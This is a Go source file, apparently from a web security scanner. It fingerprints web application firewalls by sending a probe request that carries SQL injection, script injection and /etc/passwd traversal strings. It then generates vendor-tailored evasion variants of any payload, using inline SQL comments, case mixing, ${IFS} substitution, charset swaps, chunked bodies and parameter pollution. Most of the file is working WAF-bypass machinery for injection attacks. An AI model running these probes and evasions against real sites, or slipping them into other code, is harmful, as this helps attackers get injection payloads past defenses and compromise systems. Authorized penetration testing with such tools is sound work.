package webprobe

import (
	"context"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"strings"
	"time"
)

// WAFDetectOptions configures active WAF/CDN fingerprinting against an endpoint.
type WAFDetectOptions struct {
	TargetHost  string                                                            `json:"target_host"`
	TargetPort  int                                                               `json:"target_port"`
	UseTLS      bool                                                              `json:"use_tls"`
	StrictTLS   bool                                                              `json:"strict_tls,omitempty"`
	CACertPEM   string                                                            `json:"ca_cert_pem,omitempty"`
	EnableHTTP2 *bool                                                             `json:"enable_http2,omitempty"`
	TimeoutSec  int                                                               `json:"timeout_seconds,omitempty"`
	Path        string                                                            `json:"path,omitempty"`
	Profiles    []AuthProfile                                                     `json:"profiles,omitempty"`
	ProfileName string                                                            `json:"profile_name,omitempty"`
	DialContext func(ctx context.Context, network, addr string) (net.Conn, error) `json:"-"`
}

// WAFFingerprintReport captures active WAF/CDN detection and recommended tamper techniques.
type WAFFingerprintReport struct {
	GeneratedAt        string   `json:"generated_at"`
	TargetHost         string   `json:"target_host"`
	TargetPort         int      `json:"target_port"`
	Detected           bool     `json:"detected"`
	Vendor             string   `json:"vendor"`
	Confidence         float64  `json:"confidence"`
	BaselineStatus     int      `json:"baseline_status"`
	ProvokedStatus     int      `json:"provoked_status"`
	Signals            []string `json:"signals"`
	RecommendedTampers []string `json:"recommended_tampers"`
	DurationMs         int64    `json:"duration_ms"`
}

// TamperedVariant pairs a mutation style with an encoded payload and optional Content-Type override.
type TamperedVariant struct {
	Technique   string
	Payload     string
	ContentType string
}

// DetectWAFActive compares a benign request against a provocative SQLi/XSS/LFI probe
// to fingerprint Cloudflare, AWS WAF, ModSecurity, Akamai, Imperva, or F5 BIG-IP ASM.
func DetectWAFActive(ctx context.Context, opts WAFDetectOptions) (*WAFFingerprintReport, error) {
	start := time.Now()
	normHost, err := ValidateAndNormalizeTargetHost(opts.TargetHost)
	if err != nil {
		return nil, err
	}
	port := opts.TargetPort
	if port <= 0 {
		if opts.UseTLS {
			port = 443
		} else {
			port = 80
		}
	}
	if port < 1 || port > 65535 {
		return nil, fmt.Errorf("target_port must be between 1 and 65535")
	}
	if port == 5432 {
		return nil, fmt.Errorf("SCOPE_VIOLATION: port 5432 is prohibited")
	}
	basePath := strings.TrimSpace(opts.Path)
	if basePath == "" {
		basePath = "/"
	}
	if !strings.HasPrefix(basePath, "/") || HasHTTPControlOrSpace(basePath) {
		return nil, fmt.Errorf("invalid path %q", opts.Path)
	}

	var mgr *AuthProfileManager
	if len(opts.Profiles) > 0 {
		mgr, err = NewAuthProfileManager(opts.Profiles)
		if err != nil {
			return nil, err
		}
		defer mgr.Zeroize()
	}

	timeout := opts.TimeoutSec
	if timeout <= 0 || timeout > 60 {
		timeout = 10
	}
	enableHTTP2 := true
	if opts.EnableHTTP2 != nil {
		enableHTTP2 = *opts.EnableHTTP2
	}
	client, err := NewWebProbeHTTPClientWithTLS(
		time.Duration(timeout)*time.Second,
		enableHTTP2,
		opts.DialContext,
		&TLSClientOptions{ServerName: normHost, StrictTLS: opts.StrictTLS, CACertPEM: opts.CACertPEM},
	)
	if err != nil {
		return nil, err
	}

	scheme := "http"
	if opts.UseTLS {
		scheme = "https"
	}
	baseURL := fmt.Sprintf("%s://%s", scheme, net.JoinHostPort(normHost, fmt.Sprintf("%d", port)))

	doGet := func(reqPath string) (int, http.Header, string, error) {
		req, rErr := http.NewRequestWithContext(ctx, http.MethodGet, baseURL+reqPath, nil)
		if rErr != nil {
			return 0, nil, "", rErr
		}
		req.Header.Set("User-Agent", "Ric0-WAFProbe/1.0")
		if mgr != nil && opts.ProfileName != "" {
			_ = mgr.ApplyToRequest(ctx, opts.ProfileName, req, client, baseURL)
		}
		resp, dErr := client.Do(req)
		if dErr != nil {
			return 0, nil, "", dErr
		}
		b, _ := io.ReadAll(io.LimitReader(resp.Body, 64*1024))
		_ = resp.Body.Close()
		return resp.StatusCode, resp.Header.Clone(), string(b), nil
	}

	baseStatus, baseHdr, baseBody, bErr := doGet(basePath)
	if bErr != nil {
		return nil, bErr
	}
	sep := "?"
	if strings.Contains(basePath, "?") {
		sep = "&"
	}
	provokePath := basePath + sep + "rico_waf_chk=%27%20OR%201=1--%3Cscript%3Ealert(1)%3C/script%3E&f=../../etc/passwd"
	provStatus, provHdr, provBody, pErr := doGet(provokePath)
	if pErr != nil {
		return nil, pErr
	}

	vendor, conf, signals := classifyWAFSignals(baseStatus, provStatus, baseHdr, provHdr, baseBody, provBody)
	detected := vendor != "" || (baseStatus < 400 && (provStatus == http.StatusForbidden || provStatus == http.StatusNotAcceptable || provStatus == http.StatusMethodNotAllowed))
	if detected && vendor == "" {
		vendor = "Generic Blocking WAF"
		conf = 0.72
	}

	tampers := defaultTampersForVendor(vendor)
	return &WAFFingerprintReport{
		GeneratedAt:        time.Now().UTC().Format(time.RFC3339),
		TargetHost:         normHost,
		TargetPort:         port,
		Detected:           detected,
		Vendor:             vendor,
		Confidence:         conf,
		BaselineStatus:     baseStatus,
		ProvokedStatus:     provStatus,
		Signals:            signals,
		RecommendedTampers: tampers,
		DurationMs:         time.Since(start).Milliseconds(),
	}, nil
}

func classifyWAFSignals(baseStatus, provStatus int, baseHdr, provHdr http.Header, _, provBody string) (string, float64, []string) {
	allHdr := strings.ToLower(flattenHeaderString(baseHdr) + "\n" + flattenHeaderString(provHdr))
	lowBody := strings.ToLower(provBody)
	var signals []string

	if baseStatus != provStatus && (provStatus == 403 || provStatus == 406) {
		signals = append(signals, fmt.Sprintf("status_transition:%d->%d", baseStatus, provStatus))
	}

	type wafSig struct {
		name    string
		hdrKeys []string
		bKeys   []string
		conf    float64
	}
	sigs := []wafSig{
		{"Cloudflare WAF", []string{"cf-ray", "server: cloudflare", "__cfduid", "cf-mitigated"}, []string{"attention required! | cloudflare", "cloudflare ray id"}, 0.96},
		{"AWS WAF", []string{"x-amzn-errortype", "x-amz-cf-id", "awselb", "x-amzn-waf-"}, []string{"request blocked", "aws waf"}, 0.92},
		{"ModSecurity / OWASP CRS", []string{"mod_security", "nyob", "x-mod-sec"}, []string{"mod_security", "not acceptable!", "this error was generated by mod_security"}, 0.94},
		{"Akamai Kona / Edge WAF", []string{"akamai", "x-akamai-", "ak_bmsc"}, []string{"reference #", "access denied - akamai"}, 0.91},
		{"Imperva Incapsula", []string{"x-iinfo", "visid_incap", "incap_ses", "x-cdn: imperva"}, []string{"incapsula incident id", "_incapsula_resource"}, 0.95},
		{"F5 BIG-IP ASM", []string{"bigipserver", "x-wa-info", "ts01"}, []string{"the requested url was rejected", "support id:"}, 0.93},
		{"Sucuri CloudProxy", []string{"x-sucuri-id", "server: sucuri"}, []string{"access denied - sucuri website firewall"}, 0.95},
	}

	for _, s := range sigs {
		matched := false
		for _, hk := range s.hdrKeys {
			if strings.Contains(allHdr, hk) {
				signals = append(signals, "hdr:"+hk)
				matched = true
			}
		}
		for _, bk := range s.bKeys {
			if strings.Contains(lowBody, bk) {
				signals = append(signals, "body:"+bk)
				matched = true
			}
		}
		if matched {
			return s.name, s.conf, signals
		}
	}
	if len(signals) > 0 {
		return "", 0.70, signals
	}
	return "", 0.0, nil
}

func defaultTampersForVendor(vendor string) []string {
	v := strings.ToLower(vendor)
	switch {
	case strings.Contains(v, "cloudflare"):
		return []string{"json_unicode_escape", "chunked_transfer", "double_url", "charset_content_type_swap"}
	case strings.Contains(v, "aws"):
		return []string{"json_unicode_escape", "charset_content_type_swap", "double_url", "hpp_duplicate_param"}
	case strings.Contains(v, "akamai"):
		return []string{"whitespace_comment_obfuscation", "chunked_transfer", "double_url", "hpp_duplicate_param"}
	case strings.Contains(v, "imperva"):
		return []string{"charset_content_type_swap", "whitespace_comment_obfuscation", "json_unicode_escape", "double_url"}
	case strings.Contains(v, "modsecurity"):
		return []string{"whitespace_comment_obfuscation", "sql_inline_comment", "double_url", "hpp_duplicate_param"}
	case strings.Contains(v, "big-ip"), strings.Contains(v, "f5"):
		return []string{"hpp_duplicate_param", "json_unicode_escape", "chunked_transfer", "double_url"}
	default:
		return []string{"double_url", "unicode_json", "sql_inline_comment", "case_ws_mix", "content_type_switch", "chunked_transfer", "json_unicode_escape", "charset_content_type_swap", "hpp_duplicate_param", "whitespace_comment_obfuscation"}
	}
}

// IsWAFBlockStatus reports whether an HTTP response looks like a WAF/IPS rejection.
func IsWAFBlockStatus(status int, body string) bool {
	if status == http.StatusForbidden || status == http.StatusNotAcceptable {
		return true
	}
	low := strings.ToLower(body)
	return strings.Contains(low, "cloudflare ray id") ||
		strings.Contains(low, "incapsula incident id") ||
		strings.Contains(low, "the requested url was rejected") ||
		strings.Contains(low, "generated by mod_security")
}

// GenerateTamperPayloads produces adaptive WAF evasion variants for SQLi, XSS, LFI, and SSTI payloads.
func GenerateTamperPayloads(payload, vector string, styles ...string) []TamperedVariant {
	if len(styles) == 0 {
		styles = []string{"double_url", "unicode_json", "sql_inline_comment", "case_ws_mix", "content_type_switch"}
	}
	var out []TamperedVariant
	seen := make(map[string]bool)
	add := func(tech, p, ct string) {
		k := tech + "|" + p + "|" + ct
		if !seen[k] && p != "" {
			seen[k] = true
			out = append(out, TamperedVariant{Technique: tech, Payload: p, ContentType: ct})
		}
	}

	lowVec := strings.ToLower(vector)
	for _, st := range styles {
		switch st {
		case "double_url":
			enc := url.QueryEscape(url.QueryEscape(payload))
			add("double_url", enc, "")
		case "unicode_json":
			add("unicode_json", toJSONUnicodeEscapes(payload, false), "application/json")
		case "json_unicode_escape":
			add("json_unicode_escape", toJSONUnicodeEscapes(payload, true), "application/json")
		case "sql_inline_comment":
			if strings.Contains(lowVec, "sql") {
				p := strings.ReplaceAll(payload, "UNION SELECT", "/*!50000UnIoN*//*!50000SeLeCt*/")
				p = strings.ReplaceAll(p, "AND", "/*!50000AnD*/")
				p = strings.ReplaceAll(p, "OR", "/*!50000Or*/")
				p = strings.ReplaceAll(p, " ", "/**/")
				add("sql_inline_comment", p, "")
			} else if strings.Contains(lowVec, "lfi") || strings.Contains(lowVec, "path") {
				add("double_dot_slash_evasion", strings.ReplaceAll(payload, "../", "....//"), "")
			}
		case "case_ws_mix":
			p := strings.ReplaceAll(payload, "<script>", "<ScRiPt/x>")
			p = strings.ReplaceAll(p, "<svg", "<sVg%09")
			p = strings.ReplaceAll(p, "SELECT", "sElEcT")
			p = strings.ReplaceAll(p, "UNION", "uNiOn")
			p = strings.ReplaceAll(p, " ", "\t")
			add("case_ws_mix", p, "")
		case "content_type_switch":
			add("content_type_switch_text_plain", payload, "text/plain")
		case "charset_content_type_swap":
			add("charset_content_type_swap", payload, "application/x-www-form-urlencoded; charset=ibm500")
			add("charset_content_type_swap_utf16", payload, "application/json; charset=utf-16")
		case "chunked_transfer":
			add("chunked_transfer", formatChunkedBody(payload), "chunked")
		case "hpp_duplicate_param", "hpp_duplicate":
			add("hpp_duplicate_param", "1&rico_hpp="+url.QueryEscape(payload), "application/x-www-form-urlencoded")
		case "whitespace_comment_obfuscation":
			p := payload
			if strings.Contains(lowVec, "sql") || strings.Contains(strings.ToUpper(payload), "SELECT") {
				p = strings.ReplaceAll(p, "SELECT", "SeLeCt")
				p = strings.ReplaceAll(p, "UNION", "UnIoN")
				p = strings.ReplaceAll(p, " ", "\n/*!00000*/\t")
			} else if strings.Contains(lowVec, "cmd") || strings.Contains(lowVec, "rce") {
				p = strings.ReplaceAll(p, " ", "${IFS}")
			} else {
				p = strings.ReplaceAll(p, " ", "%0a")
				p = strings.ReplaceAll(p, "<script", "<script/**/")
			}
			add("whitespace_comment_obfuscation", p, "")
		}
	}
	return out
}

// AdaptiveWAFPlan generates prioritized tamper variants matching the detected WAF vendor.
func AdaptiveWAFPlan(report *WAFFingerprintReport, payload, vector string) []TamperedVariant {
	if report == nil || len(report.RecommendedTampers) == 0 {
		return GenerateTamperPayloads(payload, vector)
	}
	return GenerateTamperPayloads(payload, vector, report.RecommendedTampers...)
}

func formatChunkedBody(payload string) string {
	if len(payload) <= 3 {
		return fmt.Sprintf("%x\r\n%s\r\n0\r\n\r\n", len(payload), payload)
	}
	mid := len(payload) / 2
	p1, p2 := payload[:mid], payload[mid:]
	return fmt.Sprintf("%x\r\n%s\r\n%x\r\n%s\r\n0\r\n\r\n", len(p1), p1, len(p2), p2)
}

func toJSONUnicodeEscapes(in string, aggressive bool) string {
	var b strings.Builder
	for _, r := range in {
		if aggressive && (r == ' ' || r == '-' || r == ';' || r == '(' || r == ')' || (r >= 'a' && r <= 'z') && (r == 's' || r == 'u' || r == 'o')) {
			fmt.Fprintf(&b, "\\u%04x", r)
			continue
		}
		switch r {
		case '<', '>', '\'', '"', '/', '=', '(':
			fmt.Fprintf(&b, "\\u%04x", r)
		default:
			b.WriteRune(r)
		}
	}
	return b.String()
}
